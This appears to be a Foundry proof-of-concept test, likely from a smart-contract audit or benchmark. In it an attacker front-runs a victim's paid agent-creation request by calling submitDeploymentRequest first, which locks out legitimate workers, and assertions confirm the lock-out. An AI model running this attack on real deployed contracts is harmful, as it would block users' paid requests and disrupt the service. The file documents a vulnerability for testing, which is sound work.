// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant WORKER1 = address(0x1111);
    address constant WORKER2 = address(0x2222);
    uint256 constant COST = 100e18;

    function _probeSubmit(address worker, bytes32 pid, bytes32 rid) internal returns (bool) {
        vm.prank(worker);
        return _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _protocol(blueprint.feeCollectionWalletAddress());
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, COST * 2);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Before attack: a legitimate worker can pick up a normal deployment request.
        bytes32 pidA = keccak256("projectA");
        vm.prank(VICTIM);
        bytes32 ridA = blueprint.createProjectIDAndDeploymentRequest(pidA, "proposalA", "urlA");
        bool okBefore = _probeSubmit(WORKER1, pidA, ridA);
        assertTrue(okBefore, "legitimate submit before attack failed");

        // Attack: victim creates a paid agent request, attacker immediately locks the pickup slot.
        uint256 balBefore = mockToken.balanceOf(VICTIM);
        bytes32 pidB = keccak256("projectB");
        vm.prank(VICTIM);
        bytes32 ridB = blueprint.createAgentWithToken(pidB, "proposalB", address(0), "urlB", address(mockToken));
        assertEq(balBefore - mockToken.balanceOf(VICTIM), COST, "fee not taken");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, ridB);
        (, address pickedWorker) = blueprint.requestDeploymentStatus(ridB);
        assertEq(pickedWorker, ATTACKER, "attacker did not lock request");

        // After attack: a fresh legitimate worker can no longer pick up the request.
        bool okAfter = _probeSubmit(WORKER2, pidB, ridB);
        assertFalse(okAfter, "fresh worker still able to pick up after attack");
    }
}
